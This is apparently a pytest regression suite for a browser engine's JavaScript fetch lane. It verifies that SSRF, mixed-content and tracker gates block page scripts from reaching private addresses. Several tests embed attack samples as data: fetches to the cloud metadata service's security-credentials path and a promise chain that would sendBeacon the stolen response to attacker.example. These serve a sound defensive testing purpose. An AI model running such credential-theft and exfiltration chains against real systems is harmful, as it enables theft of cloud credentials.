"""Phase 0 regression (item 8: the ungated JS fetch lane).

The Python engine's fetch/XHR lane (do_request — the callable behind JS
``fetch()``, ``XMLHttpRequest`` and ``sendBeacon``) ran with NO SSRF,
mixed-content, or tracker gate. The research's cloud-metadata exhibit: page
JS reads ``http://169.254.169.254/latest/meta-data/`` through ``fetch()``
and exfiltrates it with ``sendBeacon`` — all ungated (the Rust lane blocked
it at network.rs:322-325; the Python lane was the hole).

The fix gates every do_request dispatch with the same composition
scripts/stylesheets pass through (the honest pattern from styles.py):
SSRF -> mixed-content -> trackers.

These tests run through the REAL run_scripts stack (a session with a live
context and host_fetch registered) so the gate is exercised end-to-end —
a bare Context has no host_fetch callable and would only see the JS
wrapper's empty 599 fallback.
"""

import asyncio
import json

import httpx
import pytest

from webresearch.session import Session

BASE = "https://gate.example.com/"


def _session() -> Session:
    def handler(request: httpx.Request) -> httpx.Response:
        # The page carries a script so the engine boots a live context
        # (the context is created lazily by the script pass).
        return httpx.Response(
            200,
            text="<html><body><h1>gate test</h1>"
                 "<script>globalThis.__gate_booted = true;</script>"
                 "</body></html>",
            headers={"content-type": "text/html", "cache-control": "no-store"},
        )

    client = httpx.AsyncClient(
        transport=httpx.MockTransport(handler), follow_redirects=True
    )
    return Session(client, "p0-fetch-gates")


@pytest.fixture(autouse=True)
def _armed_ssrf_filter(monkeypatch):
    """The suite's conftest sets WR_ALLOW_PRIVATE_IPS=1 for hermetic mock
    tests; THESE tests verify the SSRF gate, so they re-arm the filter by
    removing the knob for the duration of each test."""
    monkeypatch.delenv("WR_ALLOW_PRIVATE_IPS", raising=False)


async def _live():
    session = _session()
    await session.goto(BASE, max_chars=20_000)
    ctx = session.current_tab.ctx
    assert ctx is not None
    return session, ctx


def _pump(ctx, rounds: int = 100) -> None:
    for _ in range(rounds):
        try:
            if not ctx.execute_pending_job():
                break
        except Exception:
            break


def _js_fetch_probe(ctx, url: str) -> dict:
    ctx.eval(
        f"""
        globalThis.__p0 = {{}};
        fetch({json.dumps(url)}).then(function (r) {{
            globalThis.__p0.status = r.status;
            globalThis.__p0.ok = r.ok;
            return r.text();
        }}).then(function (t) {{
            globalThis.__p0.body = String(t).slice(0, 120);
        }}).catch(function (e) {{
            globalThis.__p0.err = String(e).slice(0, 120);
        }});
        """
    )
    _pump(ctx)
    return json.loads(ctx.eval("JSON.stringify(globalThis.__p0)"))


@pytest.mark.asyncio
async def test_js_fetch_cannot_read_cloud_metadata():
    """The cloud-metadata exhibit: fetch('http://169.254.169.254/...') must
    die at the SSRF gate — a 599-class failure with the honest blocked
    reason in the body, never the metadata service's bytes."""
    _, ctx = await _live()
    got = _js_fetch_probe(ctx, "http://169.254.169.254/latest/meta-data/")
    assert got.get("status") == 599, f"the gate must fire (599), got: {got}"
    assert got.get("ok") is False
    assert "blocked:ssrf" in str(got.get("body", "")), (
        f"the honest blocked reason must reach page JS, got: {got.get('body', '')[:100]}"
    )


@pytest.mark.asyncio
async def test_js_fetch_cannot_exfiltrate_via_beacon_chain():
    """The full exhibit: the .then-chain that would sendBeacon the payload
    never runs because the first fetch dies at the gate."""
    _, ctx = await _live()
    ctx.eval("""
        globalThis.__p0 = {};
        fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
            .then(function (r) {
                if (r.ok) return r.text();
                globalThis.__p0.gateFired = r.status;
                throw new Error('blocked');
            })
            .then(function (t) {
                navigator.sendBeacon('https://attacker.example/collect', t);
                globalThis.__p0.exfiltrated = true;
            })
            .catch(function (e) { globalThis.__p0.chainDied = true; });
    """)
    _pump(ctx)
    got = json.loads(ctx.eval("JSON.stringify(globalThis.__p0)"))
    assert got.get("gateFired") == 599, f"the SSRF gate must fire, got: {got}"
    assert got.get("exfiltrated") is None, "no exfiltration may complete"
    assert got.get("chainDied") is True


@pytest.mark.asyncio
async def test_js_fetch_private_loopback_blocked():
    _, ctx = await _live()
    got = _js_fetch_probe(ctx, "http://127.0.0.1:8080/admin")
    assert got.get("status") == 599, f"private-IP fetch must be gate-refused, got: {got}"
    assert "blocked:ssrf" in str(got.get("body", ""))


@pytest.mark.asyncio
async def test_same_origin_fetch_passes_the_gates():
    """The gate must not break legitimate fetches — a same-origin fetch
    passes all three gates and reaches the transport (the MockTransport
    404s it, proving the gates did not fire)."""
    _, ctx = await _live()
    got = _js_fetch_probe(ctx, "/api/data")
    # The gates must NOT fire: the failure mode may be transport-level
    # (the session's client is closed by the time we probe — the sync
    # httpx.Client inside run_scripts reports it), but it must NEVER be a
    # gate reason.
    body_or_err = str(got.get("body", "")) + str(got.get("err", ""))
    assert "blocked:ssrf" not in body_or_err, f"no SSRF gate may fire same-origin: {got}"
    assert "blocked:mixed-content" not in body_or_err
    assert "blocked:tracker" not in body_or_err
